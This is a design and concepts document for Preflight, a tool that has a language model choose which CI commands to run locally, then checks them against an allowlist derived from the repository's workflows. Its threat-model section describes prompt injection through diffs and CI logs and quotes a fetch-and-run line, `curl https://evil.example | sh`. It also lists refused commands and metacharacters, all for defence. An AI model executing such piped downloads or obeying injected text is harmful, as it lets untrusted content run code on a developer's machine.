# Concepts behind Preflight

This document explains the ideas Preflight is built on and how the code in this repository applies each one. It covers change impact and test selection, diffing against a merge base, the context budget for the model, the plain-text JSON contract, the workflow-derived allowlist, exit-code verdicts, calling a model over HTTP, and how the benchmark measures triage. Statements about Preflight describe the code on `main` and name the files that implement them. [WORKFLOW_AND_LIFECYCLE.md](WORKFLOW_AND_LIFECYCLE.md) follows a `preflight check` run through the code step by step.

---

## Table of contents
1. [Why check before pushing](#1-why-check-before-pushing)
2. [Change impact and test selection](#2-change-impact-and-test-selection)
3. [Diffing against the merge base](#3-diffing-against-the-merge-base)
4. [The context budget](#4-the-context-budget)
5. [The model as a triage step](#5-the-model-as-a-triage-step)
6. [The workflow-derived allowlist](#6-the-workflow-derived-allowlist)
7. [Verdicts from exit codes](#7-verdicts-from-exit-codes)
8. [Calling the model: queueing, retries and throughput](#8-calling-the-model-queueing-retries-and-throughput)
9. [Measuring triage: the benchmark](#9-measuring-triage-the-benchmark)
10. [Secrets and isolation](#10-secrets-and-isolation)
11. [What Preflight does not do](#11-what-preflight-does-not-do)
12. [References](#12-references)

---

## 1. Why check before pushing

A developer or a coding agent edits code, pushes a branch, and waits for GitHub Actions. When CI fails on a test, a type error or a lint rule that the diff broke, that wait was wasted. Running the whole CI suite locally after every edit costs about as much as waiting for CI. Skipping local checks produces broken pull requests.

Preflight sits between the two. Before a push it looks at what changed, picks the few CI commands most likely to fail because of that change, runs them locally, and reports their real exit codes. The pipeline has three stages, plus a fourth for failures that already happened:

```
1. Gather    Plain code. The diff against the merge base, the import graph, and the
             commands in .github/workflows/*.yml, trimmed to a token budget.
2. Think     One model call. The model returns likely failures and the scoped CI
             commands to run, as JSON.
3. Verify    Plain code. Each proposed command must match a workflow command.
             Allowed commands run with shell: false; the verdict comes from exit codes.
4. Explain   For a CI run that already failed: one model call over the log and the
             diff, then an optional local re-run of the failing command.
```

The design rests on one rule, which the README calls the Core Trust Invariant:

> The model decides *what* to check. Real allowlisted CI commands decide pass or fail through their exit codes. Preflight never says "CI will pass", only "these checks passed" or "these checks failed".

The model's output is advice. A wrong answer from the model can make Preflight run the wrong check or skip a useful one, but it cannot turn a failing command into a pass, and it cannot run a command that CI does not run. Sections 6 and 7 show how the code enforces that.

---

## 2. Change impact and test selection

### Regression test selection
Choosing which tests to run after a change is an old problem called regression test selection. Rothermel and Harrold (1996) framed it as a trade-off. A *safe* technique selects every test whose result could change, which usually means analysing what each test executes. A cheaper technique selects fewer tests and accepts that it may miss one. Test impact analysis, as practised in industry, builds a map from source files to the tests that exercise them and runs only the tests mapped to changed files. Facebook's predictive test selection (Machalica et al., 2018) goes further and trains a model on past test results to predict which tests a change will break.

Preflight is not a safe technique. It combines a static import graph, which is cheap and deterministic, with a language model that reads the diff and the workflow commands. Neither proves that a skipped test would pass. That is acceptable only because the verdict comes from what actually ran (section 7), and because Preflight reports which commands ran instead of claiming anything about the rest of CI.

### The static import graph
`findAffectedTestsAndNeighbors` in `src/gather/import-graph.ts` builds the graph in four steps:

1. Walk the repository for JavaScript, TypeScript and Python files (`.ts .tsx .mts .cts .js .jsx .mjs .cjs .py`). It skips `node_modules`, `.git`, `dist`, `coverage`, virtual environments, tool caches and `bench/cases`. It skips files over 512 KiB, files that look binary, and files whose real path leaves the repository.
2. Extract imports from each file. For JavaScript and TypeScript it reads `import`, `export ... from`, `require()` and dynamic `import()` with a literal specifier, after stripping comments, and keeps only relative specifiers (`./` and `../`). Package imports and path aliases are ignored. For Python it reads `import x` and `from x import y`, joins continued lines, and skips comments and triple-quoted strings.
3. Resolve each import to a file in the repository. JavaScript imports try the listed extensions and `index` files, and a `.js` specifier also tries the TypeScript sources it may have been compiled from. Python absolute imports are looked up under the repository root, `src/`, `lib/` and the importing file's own directory, as a module (`x.py`) or a package (`x/__init__.py`). Relative imports (`from . import x`) are resolved from the importing file.
4. Record an edge from the importing file to the imported file, in a forward map and a reverse map.

Let $R$ be the "is imported by" relation and $\Delta$ the set of changed files. The affected tests are the test files reachable from $\Delta$ by following $R$ any number of times:

$$A(\Delta) = \{\, t \in T \mid t \in \Delta \ \lor\ \exists\, d \in \Delta : d \mathrel{R^{+}} t \,\}$$

where $T$ is the set of test files. The code computes this with a breadth-first search over the reverse map. A file is a test file when its name matches `*.test.*`, `*.spec.*`, `test_*.py` or `*_test.py`, or when it sits under a `test`, `tests` or `__tests__` directory.

The *neighbors* are the direct importers and direct imports of each changed file that are neither changed nor tests. They give the model the code around the change.

### Where the graph is blind
A static import graph misses dependencies that are not import statements:
- Imports built at run time, such as `require(variable)` or `importlib.import_module(name)`.
- Tests that read fixtures, snapshots, configuration or data files.
- Changes to `package.json`, lockfiles, `tsconfig.json`, linters' configs or the workflows themselves, which can break every job without any import edge.
- Imports through package names or path aliases, such as a workspace package or a `tsconfig` `paths` entry. Only relative JavaScript specifiers are followed.

The model sees the full diff and the workflow commands, so it can still choose a check for these cases, but nothing guarantees it.

---

## 3. Diffing against the merge base

A branch diff should show what the branch changed, not what `main` changed since the branch started. `git diff main` compares against the tip of `main`, so it includes upstream commits as reverse changes. The fix, which is what `git diff main...HEAD` does, is to diff against the merge base: the best common ancestor of the base ref and `HEAD`.

```
          A---B---C   HEAD (your branch)
         /
    D---E---F---G     main
        ^
        merge base
```

`collectGitDiff` in `src/gather/git.ts` does this:

1. **Resolve the base ref.** It uses `--base` when given, after checking that it is a commit and does not start with `-`. Otherwise it tries `origin/main`, `main`, `origin/master`, `master`, then `HEAD`, and takes the first that exists.
2. **Find the merge base** with `git merge-base <base> HEAD`. If that fails, for example on an unborn `HEAD` or in a shallow clone, it falls back to the base ref itself.
3. **Diff the working tree** against the merge base with `git diff <merge-base>`. This covers committed, staged and unstaged changes to tracked files.
4. **Add untracked files** from `git ls-files --others --exclude-standard` as synthetic "new file" diffs. A file over 256 KiB is replaced by a one-line placeholder, a binary file by a `Binary files ... differ` line, and a symlink that resolves outside the repository is left out.

Every `git diff` call passes `--no-color --no-relative --no-ext-diff --no-textconv --src-prefix=a/ --dst-prefix=b/`. These flags make the output independent of the user's git configuration. Without them, `color.ui=always` would add ANSI escapes, `diff.external` or a textconv driver would replace the diff with another program's output, a prefix setting would break the `a/` and `b/` paths the parser expects, and `diff.relative` would limit the diff to the current subdirectory.

The parser reads changed paths from `--name-status` output and from the diff's file headers. Inside a `diff --git` block it ignores everything after the first `@@` until the next `diff --git` header. For a diff without those headers it counts the lines each `@@` header announces, so a body line such as `--- x` or `+++ y` is not read as a file header.

---

## 4. The context budget

### Estimating tokens
The model has a limited context window, and a free tier may charge requests against a tokens-per-minute quota. Preflight bounds what it sends without loading a tokenizer. `estimateTokens` in `src/gather/budget.ts` uses the common rule of thumb of four characters per token:

$$\hat{T}(s) = \left\lceil \frac{|s|}{4} \right\rceil$$

The default budget is $\hat{T} \le 20{,}000$, so the gathered context is held to $20{,}000 \times 4 = 80{,}000$ characters. The budget covers the gathered context body. The system prompt, the short header lists and, on a retry, the error feedback come on top of it.

### Priority tiers
The context is built from sections in a fixed priority order. Each section gets whatever characters are left after the sections before it:

| Priority | Section | Contents |
| :--- | :--- | :--- |
| 1 | `git_diff` | The diff, headed by the base ref and the changed-file list (first 50 paths). |
| 1b | `recent_ci_log` | With `check --log`, and always in `explain`: the tail of the log, at most 8,000 characters and at most a quarter of the budget. |
| 2 | `ci_commands` | Every workflow command with its file, job, step and working directory. |
| 3 | `affected_tests` | The source of each affected test file (section 2). |
| 4 | `changed_files` | The source of each changed file that is not already an affected test. |
| 5 | `neighbors` | The source of each neighbor file. |

A section that does not fit whole is cut with a `...[truncated]` marker, or dropped if fewer than about 24 characters of body would remain. A cut log keeps its tail, because the end of a CI log usually holds the error. The result lists every cut or dropped section in `truncatedSections`, lowest priority first.

One rule bends the strict order. If the diff alone is larger than the budget, or the diff plus the log reserve is, the diff gives up space so the log and the CI commands still appear. The reserves are:

$$\text{reserve}_{\text{log}} = \min(8{,}000 + w,\ \lfloor 0.25 \times 80{,}000 \rfloor) \qquad \text{reserve}_{\text{ci}} = \min(8{,}000,\ \lfloor 0.15 \times 80{,}000 \rfloor)$$

where $w$ is the length of the log's Markdown wrapper. A huge diff therefore cannot push the workflow commands, which the model needs to propose anything, out of the prompt.

---

## 5. The model as a triage step

### One call, plain-text JSON
`runThink` in `src/think/index.ts` makes one chat completion call. The system prompt in `src/think/prompt.ts` asks for a single raw JSON object:

```json
{
  "likely_failures": [
    {"category": "test", "target": "test/client.test.ts", "reason": "...",
     "file": "src/clients/http.ts", "line": 98, "confidence": 0.85}
  ],
  "affected_jobs": ["test", "typecheck"],
  "commands": ["npx vitest run test/client.test.ts", "npm run typecheck"],
  "notes": "..."
}
```

Preflight does not use provider tool calling or `response_format: json_schema`. Support for those differs between Ollama, Gemini's OpenAI-compatible endpoint, OpenRouter models and self-hosted servers, and a contract written into the prompt behaves the same on all of them. ADR-001 in [docs/DECISIONS.md](docs/DECISIONS.md) records the decision.

The cost of a prompt-level contract is that the model may not follow it. `extractJsonText` in `src/think/schema.ts` accepts the usual deviations. It tries, in order: a fenced code block (a `json` block that parses first), the whole text, the first balanced `{...}` object outside string literals (checking up to 100 candidates), and the span from the first `{` to the last `}`. `validateThinkOutput` then checks the required fields and their types.

### At most one retry
If the first answer fails to parse or validate, Preflight sends the conversation back once with the model's answer and the exact validation errors appended. If the second answer also fails, the stage throws `ThinkValidationError` and the run ends with an error. It does not loop and it does not guess. Usage and provider timing from both attempts are summed in the telemetry.

### Bounded output, reasoning off
The completion is capped at `max_completion_tokens: 1500`. A short cap keeps latency low on a local 7B model and keeps quota-based free tiers from reserving a large completion. Reasoning is off by default. `--think` adds `reasoning_effort: "low"`, and adds `reasoning_format: "parsed"` only for `groq` and `cerebras`, because other OpenAI-compatible APIs reject that field.

### What the model is told about commands
The prompt tells the model to propose only scoped versions of the listed workflow commands, with the same tool and subcommand, never to scope a type checker to files, and never to use shell operators or `..`. These instructions improve the proposals, but Preflight does not rely on them. The allowlist in section 6 enforces every one of them in code.

---

## 6. The workflow-derived allowlist

### Threat model
The model's output is untrusted. The model reads the diff, file contents and, with `--log` or `explain`, a CI log, and all of these can contain text written by someone else. A prompt injection in a changed file could ask the model to propose `curl https://evil.example | sh`. OWASP lists prompt injection as the first risk for LLM applications (LLM01). Preflight's answer is to treat every proposed command as hostile and accept only commands that the repository's own CI already runs.

### No shell
Accepted commands run with `child_process.spawn(binary, args, { shell: false })`. With no shell, metacharacters have no meaning, but Preflight still refuses them, because a command that needs them is not one CI ran as a plain command. `tokenizeCommand` in `src/verify/shell-text.ts` splits on spaces and tabs, honours single and double quotes, and refuses:

- newlines, carriage returns and NUL bytes;
- backticks, `$(` and `${` anywhere, even inside quotes;
- unquoted `;`, `|`, `&`, `$`, `>`, `<`, `(`, `)` and `\`.

### Baselines
The allowed commands come from the workflows. `loadWorkflowCommands` in `src/gather/workflows.ts` reads every `.github/workflows/*.yml` and `*.yaml` file with js-yaml 4's default safe schema. That schema builds plain data only, with no custom types and no code. Each `run:` step in a POSIX shell (`sh`, `bash`, `dash`, `ash`, `ksh`, `zsh`, or no `shell:` at all) is split into one command per logical line. Steps that use `pwsh`, `python`, `cmd` or another shell are skipped. The parser fails closed: a file that does not parse, a file that is not a single mapping, or a value of the wrong type where the shell or directory matters yields no commands for the affected step, job or file. Section 1 of [WORKFLOW_AND_LIFECYCLE.md](WORKFLOW_AND_LIFECYCLE.md) lists the splitting rules.

Each workflow line is turned into baselines. `splitBaselineSegments` splits a line at `&&` and cuts it at the first unquoted `|`, `;`, `>`, `<` or `#` comment, keeping the part before it: `npm test | tee out.txt` gives the baseline `npm test`. A `cd` segment updates the working directory for the segments after it. Leading `KEY=VALUE` assignments are removed. A segment the tokenizer refuses (an unquoted `$VAR`, a `${{ }}` expression, ...) is skipped, and an unsafe or unmodelled directory change stops the rest of the line. Each remaining segment becomes a baseline with its tokens and its *signature*.

### Exact and scoped matches
A signature is the runner, tool and subcommand at the start of a command. Runners such as `npx`, `pnpm exec`, `uv run`, `poetry run` or `python -m` stay part of it, so `npx vitest run test/a.test.ts` has the signature `npx vitest run` and does not match a baseline that uses `pnpm exec vitest run`. Script commands such as `npm run lint` keep the script name in the signature. `checkCommandAllowlist` in `src/verify/allowlist.ts` accepts a candidate in one of two ways:

1. **Exact match.** Its tokens equal a baseline's tokens.
2. **Scoped match.** Its signature equals a baseline's signature, the tool allows scoping, and its arguments pass validation. Every flag the baseline has must stay in the candidate, at the same position relative to `--`, so a candidate cannot drop `--check` or `--strict`. The baseline's positional arguments may be replaced by narrower paths: `npx eslint .` can become `npx eslint src/cli.ts`. Any other argument must be a repository-relative path that exists inside the repository, a selection flag such as a pytest node ID, jest `--testPathPattern` or `--findRelatedTests`, or one of a small set of harmless flags such as `--verbose`, `--bail` or `--maxfail 2`.

Roughly, with $B$ the set of baselines, $\sigma$ the signature function, $\text{flags}$ a command's flags and $\text{extra}$ the arguments a candidate adds:

$$\text{allowed}(c) \iff \exists\, b \in B : c = b \ \lor\ \big(\sigma(c) = \sigma(b) \land \text{scopable}(\sigma(b)) \land \text{flags}(b) \subseteq \text{flags}(c) \land \text{safe}(\text{extra}(c, b))\big)$$

The formula leaves out flag positions and the per-tool rules. These checks run before or alongside the match:

- **Never-run list.** Some commands are refused even when a workflow runs exactly the same text (see below).
- **Exact-match-only tools.** Tools that are not modelled, and tools with side effects, never accept scoping. These include `make`, `just`, `gradle`, `nx`, `turbo`, `git`, `gh`, `docker`, `curl`, `pip` and file utilities such as `rm`.
- **Type checkers.** `tsc`, `vue-tsc`, and package scripts that run them must repeat the CI arguments exactly. Given file arguments, `tsc` ignores `tsconfig.json`, so a scoped type check can pass when the real one fails.
- **Dangerous flags.** Flags that run code or change behaviour, such as `--eval`, `--require`, `--import`, `--config`, `--fix`, `--write`, `--updateSnapshot` or `--exit-zero`, are refused unless the baseline already has them verbatim.
- **Test filters.** Test-name filters (`-t`, `--testNamePattern`, `-k`, `--grep`), pytest markers (`-m`) and pytest's `--lf` and `--sw` are refused unless the baseline has them. They can leave out the one failing test and still exit `0`.
- **Test-like targets.** Positional arguments to `vitest` and `jest`, and to runners that import every file they are given (`pytest`, `mocha`, `ava`, `tape`, `node --test`, ...), must look like test files or test directories. A filter that matches no test can exit `0` under `passWithNoTests`, and the other runners would execute a non-test file. `vitest related` and `--findRelatedTests` are exempt, because they take source files.
- **Package scripts.** For `npm test`, `npm run <script>` and the like, Preflight reads the script body from the nearest `package.json` (`src/verify/package-scripts.ts`). A script that runs `tsc` is exact-match only, a script that runs a test runner takes only test-like targets, and a script whose body cannot be read takes no new positionals.
- **Paths and binaries.** Any `..` segment is refused, and so are absolute, home-relative, URL-scheme and Windows-drive paths. A path-qualified binary such as `/tmp/x/python` must appear verbatim in a workflow. `@args.txt` argument files are refused.
- **Working directory.** A command runs in the directory CI ran it in. That directory must resolve, after following symlinks, to a directory inside the repository.

Tools that Preflight does not model fall into the exact-match-only rule. This keeps the allowlist from accepting arguments it does not understand.

### The never-run list
Some commands are wrong to run on a developer's machine even if CI runs them, because locally they act with the developer's credentials or change the checkout. `neverRunLocallyReason` in `src/verify/never-run.ts` refuses them before any matching. The list covers:
- privilege escalation (`sudo`, `doas`, `su`, `pkexec`);
- registry publishing and account commands (`npm publish`, `npm version`, `changeset publish`, `semantic-release`, `twine upload`, `cargo publish`, `vsce publish`, ...);
- every `git` subcommand outside a read-only allowlist (`diff`, `status`, `log`, `show`, `ls-files`, `rev-parse`, `fetch`, ...);
- every `gh` command that writes, including `gh api` calls with a method other than `GET`, or with fields (`-f`, `-F`, `--input`) and no explicit `GET`;
- container registry pushes and logins;
- hosting and deploy CLIs, cloud and cluster CLIs, and infrastructure tools;
- scripts and task-runner targets whose name has `publish`, `release` or `deploy` as a word, and scripts run by a path with such a name.

Matching works on tokens. A tool is still found behind a wrapper such as `npx` or `pnpm exec`, after an `@version` pin, and inside a quoted `sh -c "..."` snippet up to three levels deep. Test-filter values, workspace names and test paths are skipped, so `--grep publish` or `test/sudo` do not trigger a refusal. A name that starts with a check word, such as `test:release-notes`, is treated as a check.

### Planning
`planCommands` in `src/verify/plan.ts` applies the allowlist to the proposed commands in order. It drops duplicates, both the same text and the same binary, arguments and directory. It refuses commands the allowlist rejects, and it refuses allowed commands beyond the eighth (`DEFAULT_MAX_COMMANDS = 8`). The same function feeds `preflight check` and the benchmark scorer. The benchmark has no checkout, though, so it guesses a package script's kind from its name and does not check paths or working directories on disk.

---

## 7. Verdicts from exit codes

### What an exit code proves
By convention a process exits `0` on success and non-zero on failure. Test runners, linters and type checkers follow it, so a non-zero exit is reliable evidence that a check failed. Preflight records each command's exit code, its duration and the last 32 KiB of stdout and stderr. A command that exceeds the timeout (60 s by default) gets `SIGTERM` sent to its whole process group, then `SIGKILL` after a grace period of at most 2 s, and its status is `timed_out`.

### The zero-test problem
An exit code of `0` is weaker evidence. A runner can exit `0` after running nothing: vitest or jest with `passWithNoTests` when a filter matches no file, `node --test` on a file with no tests, or `go test` on a package without test files. pytest itself exits with code 5 when it collects no tests, which Preflight already counts as a failure, but a wrapper script can turn that into `0`. A pass that ran nothing proves nothing.

`outputShowsZeroTestsRan` in `src/verify/zero-tests.ts` reads the output of commands that exited `0`. It looks for whole lines that runners print only when nothing ran, such as `No test files found, exiting with code 0`, `Tests:  0 total`, `no tests ran in 0.01s`, `# tests 0` or `? pkg [no test files]`. If one appears and no line says a test ran (`3 passed`, `# pass 3`, `ok pkg`), the status is `no_tests_ran`. This is the only place the verdict depends on output text rather than exit codes, and it can only move a result away from `passed`.

### The verdict
`runVerify` in `src/verify/index.ts` combines the results in this order:

| Condition | Verdict | Message | `check` exit |
| :--- | :--- | :--- | ---: |
| Any executed command failed or timed out | `failed` | `these checks failed` | 1 |
| No command executed (none proposed, or all refused) | `no_checks_run` | `no allowlisted checks were executed` | 0 |
| Commands executed, but every one was `no_tests_ran` | `no_checks_run` | `checks ran but no tests were executed` | 0 |
| At least one `passed`, and another was `no_tests_ran` | `passed` | `these checks passed, but some ran zero tests` | 0 |
| At least one `passed`, nothing else | `passed` | `these checks passed` | 0 |

`no_checks_run` exits `0` on purpose. A repository with no workflows, or a diff that touches only docs, should not block a push. The message says plainly that nothing was verified, so an agent reading `--json` can tell a real pass from an empty one.

---

## 8. Calling the model: queueing, retries and throughput

### One provider-agnostic client
Every model call goes through `OpenAICompatibleClient` (`src/clients/openai-compatible.ts`) to `POST {baseUrl}/chat/completions`. The same request shape works with Ollama's OpenAI-compatible API, Groq, Gemini's OpenAI endpoint, OpenRouter, OpenAI, Cerebras, and servers such as vLLM, LM Studio or llama.cpp. The default is a local Ollama server with `qwen2.5-coder:7b`, which needs no API key and costs nothing per call.

### Single-flight queue
`SingleFlightQueue` in `src/clients/http.ts` runs one request at a time per process, in arrival order. Each task is chained onto the tail of a promise, and a failed task does not block the next one. One request at a time keeps a laptop GPU from thrashing and keeps a free tier's requests-per-minute limit in reach. The benchmark relies on the same queue when it runs cases one after another.

### Retries with `Retry-After` and backoff
HTTP `429 Too Many Requests` (RFC 6585) and `503 Service Unavailable` (RFC 9110) usually mean "try again later". Other 4xx and 5xx responses are not retried. Up to 3 retries are made, so a call can take up to 4 attempts. The delay before retry $k$ (counting from 0) is:

- **With a `Retry-After` header.** RFC 9110 §10.2.3 allows either delta-seconds or an HTTP date. Preflight accepts both, plus ISO-8601 dates, and waits that long, capped at 60 s.
- **Without one.** Exponential backoff with "equal jitter", as described in the AWS Architecture Blog post on backoff and jitter:

$$d_k = \min\!\big(10{,}000,\ 500 \times 2^{k}\big)\ \text{ms}, \qquad \text{delay}_k = d_k \times \left(\tfrac{1}{2} + \tfrac{1}{2}\,u\right),\ u \sim U[0,1]$$

So the three retries wait 250 to 500 ms, 500 to 1,000 ms and 1,000 to 2,000 ms. Jitter spreads retries out, so many clients that failed together do not retry together.

Every call has a deadline: 120 s from the CLI (`DEFAULT_CLI_LLM_TIMEOUT_MS`), counted across all attempts of that call. A backoff wait is shortened to the time left. If a timeout fires while a response body is still arriving, it is reported as a timeout, not as an empty or invalid body.

### Throughput
The Speed & Telemetry panel reports tokens per second for the completion:

$$\text{tok/s} = \begin{cases} \dfrac{\text{completion\_tokens}}{\text{time\_info.completion\_time}} & \text{if the provider reports } \texttt{time\_info} \text{ (Cerebras)} \\[2ex] \dfrac{\text{completion\_tokens}}{\text{think\_ms} / 1000} & \text{otherwise} \end{cases}$$

The two are not the same measurement. `time_info.completion_time` is the provider's decode time. `think_ms` is the client's wall time for the whole stage, which also contains network time, queueing on the provider, prompt processing (prefill) and, after a validation failure, the second attempt. The wall-time figure is therefore a lower bound on decode speed. `tok_per_s_source` (`time_info` or `wall_time`) says which one a report used.

---

## 9. Measuring triage: the benchmark

### What it measures
`preflight bench` runs in `mode: triage` over 35 curated public pull requests in `bench/cases/`. 25 of them failed CI and 10 passed. For each case the model sees the changed file paths and the CI commands, proposes commands, and the scorer checks those commands against the allowlist. Nothing is checked out and nothing runs. The benchmark therefore measures the choice of checks, not whether a local run would reproduce the failure.

By default the CI commands are the repository's real `.github/workflows/*.yml` at the case's `head_sha`. They are fetched with read-only `gh api` requests, cached in `~/.cache/preflight-bench/`, parsed with Preflight's own workflow parser and checked with the real allowlist. `--baseline table` selects the legacy hand-written command table, which is kept only to reproduce the committed Gemini run.

### Metrics
- **Caught.** A failing case is caught when an allowed proposed command matches the case's failing CI command, or is a legal scoping of it.
- **Catchable.** A failing case is catchable when some allowed command could match its failing command. Cases whose failing command runs inside a workflow action, such as `pre-commit/action`, cannot be caught by any `run:` step. They are uncatchable by design and are left out of the recall denominator.
- **Recall** $= \dfrac{\text{caught}}{\text{catchable}}$.
- **False alarm.** A passing case is a false alarm when the model lists any likely failure. The rate is $\dfrac{\text{false alarms}}{\text{passing cases}}$.
- **Precision** $= \dfrac{\text{caught}}{\text{caught} + \text{false alarms}}$. This mixes two kinds of event: a catch is command-based, while a false alarm is claim-based. It is not the precision of the commands.
- **Allowlist refusals.** Proposed commands the allowlist refused. Commands past the 8-command cap are listed with the cap reason but not counted.
- **Allowed commands proposed.** A cost proxy: proposing more allowed commands means running more of CI.

### Why a baseline matters
A model's numbers mean little without a trivial strategy to compare against. The built-in no-LLM baseline proposes the first 8 allowed workflow commands in file order and flags every changed file. On the real workflows it catches 21 of 21 catchable cases, but it raises a false alarm on all 10 passing cases and proposes 224 allowed commands, 6.4 per case. It wins on recall by running nearly everything. A model only adds value if it keeps recall while running fewer commands, or raises fewer false alarms. No model run in real-workflow mode has been committed yet. The committed Gemini run used the legacy table, and replayed against the real workflows its predictions catch 11 of 25 with 44 refusals. That replay is only indicative, because the model saw the table in its prompt.

ADR-006 in [docs/DECISIONS.md](docs/DECISIONS.md) states the honesty rule: report only committed runs, with exact denominators, and show misses, false alarms and refusals.

---

## 10. Secrets and isolation

- **No repo-local `.env`.** Preflight loads `~/.config/preflight/.env` (or `$XDG_CONFIG_HOME/preflight/.env`) when it exists, or an explicit `--env-file`. It never loads `.env` from the analysed repository. Otherwise an untrusted repository could set `PREFLIGHT_BASE_URL` and receive the user's key. Values already in the environment are never overwritten.
- **Keys stay with their endpoints.** A provider-specific key such as `GROQ_API_KEY` is sent only to that preset's default URL. With a custom base URL, only `PREFLIGHT_API_KEY` is sent. A base URL with embedded `user:password@` credentials is rejected, because the URL appears in reports.
- **Child processes lose the keys.** `buildSanitizedChildEnv` in `src/verify/runner.ts` removes `PREFLIGHT_API_KEY` and the six provider key variables before spawning a verify command. The `gh` processes that `explain` and `bench` run get the same treatment.
- **Redaction.** `redactSecrets` replaces configured keys, `Bearer` tokens, `Authorization` headers and common key prefixes (`sk-`, `csk-`, `gsk_`, `AIza`) with `[REDACTED]`, and removes `user:password@` from URLs. It runs on terminal output, `--json`, benchmark artifacts and error messages. The reported base URL also has sensitive query parameters redacted.

---

## 11. What Preflight does not do

- **Promise that CI will pass.** It runs a few scoped commands. Remote CI may use secrets, a matrix of operating systems, service containers, or jobs Preflight never ran.
- **Select tests safely.** The import graph is static and the model can skip a check that would have failed (section 2).
- **Run commands that CI does not run.** A useful command missing from the workflows is refused. So is a workflow command built from shell expansions (`$VAR`, `${{ }}`), one in a non-POSIX shell, and one run by an action (`uses:`).
- **Run publish, deploy, write or privileged commands**, even when CI runs them verbatim (section 6).
- **Sandbox the commands it runs.** Allowed commands run with the user's permissions, in the user's working tree. The allowlist limits *which* commands run, not what a test suite does once it starts.
- **Count tokens exactly.** The context budget uses $\lceil |s|/4 \rceil$.
- **Understand every workflow feature.** Matrix values, `${{ }}` expressions, reusable workflows and composite actions are not expanded. A workflow segment that contains `${{ ... }}` never becomes a baseline, because the tokenizer refuses `${`.
- **Benchmark execution.** `preflight bench` scores proposals statically. The two reproductions in [bench/REPRO.md](bench/REPRO.md) were run by hand, and Preflight's allowlist would refuse those commands against those repositories' workflows.

---

## 12. References

### Test selection
- [G. Rothermel and M. J. Harrold, "Analyzing regression test selection techniques," IEEE Transactions on Software Engineering 22(8), 1996](https://doi.org/10.1109/32.536955). Defines safe selection and a framework for comparing techniques by inclusiveness, precision, efficiency and generality.
- [M. Machalica, A. Samylkin, M. Porth and S. Chandra, "Predictive Test Selection," 2018](https://arxiv.org/abs/1810.05286). Facebook's learned test selection over historical results.
- [The Rise of Test Impact Analysis (martinfowler.com)](https://martinfowler.com/articles/rise-test-impact-analysis.html). Mapping changed files to the tests that cover them.

### Git and GitHub
- [git-merge-base](https://git-scm.com/docs/git-merge-base). Common ancestors and how a branch diff is based on them.
- [git-diff](https://git-scm.com/docs/git-diff). The `A...B` form and the `--no-relative`, `--no-ext-diff`, `--no-textconv` and prefix options.
- [githooks: pre-push](https://git-scm.com/docs/githooks). When the `pre-push` hook runs and how its exit status stops a push.
- [Workflow syntax for GitHub Actions](https://docs.github.com/en/actions/reference/workflows-and-actions/workflow-syntax). `jobs`, `steps`, `run`, `shell`, `working-directory` and `defaults`.
- [REST API: workflow jobs](https://docs.github.com/en/rest/actions/workflow-jobs). Listing a run's jobs and downloading a job's log, which `explain` uses through `gh api`.
- [gh api](https://cli.github.com/manual/gh_api). The GitHub CLI command both `explain` and `bench` call.

### Shells, YAML and processes
- [POSIX Shell Command Language](https://pubs.opengroup.org/onlinepubs/9799919799/utilities/V3_chap02.html). Quoting, operators and here-documents that the workflow splitter models.
- [YAML 1.2.2 specification](https://yaml.org/spec/1.2.2/) and [js-yaml](https://github.com/nodeca/js-yaml). The parser and its default safe schema.
- [Node.js child_process](https://nodejs.org/api/child_process.html). `spawn` with `shell: false`, `detached` process groups and signals.

### Security
- [OWASP OS Command Injection Defense Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/OS_Command_Injection_Defense_Cheat_Sheet.html). Allowlisting commands and passing arguments without a shell.
- [OWASP LLM01: Prompt Injection](https://genai.owasp.org/llmrisk/llm01-prompt-injection/), from the [OWASP Top 10 for LLM Applications](https://owasp.org/www-project-top-10-for-large-language-model-applications/). Why model output that drives tools must be treated as untrusted.

### HTTP and model APIs
- [RFC 9110: HTTP Semantics](https://www.rfc-editor.org/rfc/rfc9110.html). `503 Service Unavailable` and the `Retry-After` header (§10.2.3).
- [RFC 6585: Additional HTTP Status Codes](https://www.rfc-editor.org/rfc/rfc6585.html). `429 Too Many Requests`.
- [Exponential Backoff And Jitter (AWS Architecture Blog)](https://aws.amazon.com/blogs/architecture/exponential-backoff-and-jitter/). The "equal jitter" formula the client uses.
- [OpenAI API reference: Chat Completions](https://platform.openai.com/docs/api-reference/chat). The request and response shape every preset speaks.
- [Ollama OpenAI compatibility](https://docs.ollama.com/api/openai-compatibility). The local default's `/v1/chat/completions` endpoint.

### Test runners
- [pytest exit codes](https://docs.pytest.org/en/stable/reference/exit-codes.html). Exit code 5 when no tests are collected.
- [Vitest `passWithNoTests`](https://vitest.dev/config/#passwithnotests) and [Jest `--passWithNoTests`](https://jestjs.io/docs/cli#--passwithnotests). The settings that let a run with no tests exit `0`.

### Agent integration
- [Agent Skills specification](https://agentskills.io/specification). The format of `skills/preflight/SKILL.md`.
